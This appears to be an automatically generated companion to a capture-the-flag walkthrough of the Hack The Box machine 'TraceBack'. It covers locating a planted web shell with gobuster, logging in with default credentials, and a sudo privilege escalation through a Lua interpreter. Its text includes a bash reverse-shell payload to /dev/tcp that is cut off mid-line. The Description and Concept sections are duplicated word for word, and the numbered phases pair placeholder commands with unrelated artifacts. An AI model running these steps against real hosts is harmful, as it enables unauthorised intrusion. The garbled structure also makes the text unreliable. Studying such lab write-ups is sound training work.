# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-95F3AECFBC89C9E1`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/TraceBack/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/TraceBack/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, Recon Port scan 22/tcp ssh 80/tcp http Page check and web-content enumerate I kicked off a gobuster in the background, but it wouldn’t find anything. I googled the term “Some of the best web shells that you might need”, and the top hit was a nice match: So we guess there are some web-shells created by Xh4H. So we need to find a word list of web-shell's name. https://github.com/TheBinitGhimire/Web-Shells.git Then we can make a wordlist and we can use the gobuster to catch the valid web-shell. gobuster dir -u http://{target_ip}/ -w webshell.txt /smevk.php would be our target. And there is a login page which is so cool. By check the smevk.php source code, we can get the default credit admin:admin To be honest, this web shell is so cool and attractive, so many interesting parts and modules, but for us, we only need to handle a reverse shell. payload: /bin/bash -c "bash -i >& /dev/tcp/10.

## Concept

1, Recon Port scan 22/tcp ssh 80/tcp http Page check and web-content enumerate I kicked off a gobuster in the background, but it wouldn’t find anything. I googled the term “Some of the best web shells that you might need”, and the top hit was a nice match: So we guess there are some web-shells created by Xh4H. So we need to find a word list of web-shell's name. https://github.com/TheBinitGhimire/Web-Shells.git Then we can make a wordlist and we can use the gobuster to catch the valid web-shell. gobuster dir -u http://{target_ip}/ -w webshell.txt /smevk.php would be our target. And there is a login page which is so cool. By check the smevk.php source code, we can get the default credit admin:admin To be honest, this web shell is so cool and attractive, so many interesting parts and modules, but for us, we only need to handle a reverse shell. payload: /bin/bash -c "bash -i >& /dev/tcp/10.

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

gobuster, file, git

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:

		This site has been owned
		I have left a backdoor for all the net. FREE INTERNETZZZ
		 - Xh4H -

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
- sysadmin -
I have left a tool to practice Lua.
I'm sure you know where to find it.
Contact me if you have any question.

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
#################################
-------- OWNED BY XH4H  ---------
- I guess stuff could have been configured better ^^ -
#################################

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
ls -la
sudo -l
nano privesc.lua
sudo -u sysadmin /home/sysadmin/luvit privesc.lua
rm privesc.lua
logout
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
Matching Defaults entries for webadmin on traceback:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User webadmin may run the following commands on traceback:
    (sysadmin) NOPASSWD: /home/sysadmin/luvit

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** uid=1000(webadmin) gid=1000(webadmin) groups=1000(webadmin),24(cdrom),30(dip),46(plugdev),111(lpadmin),112(sambashare)

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/TraceBack/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/TraceBack/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
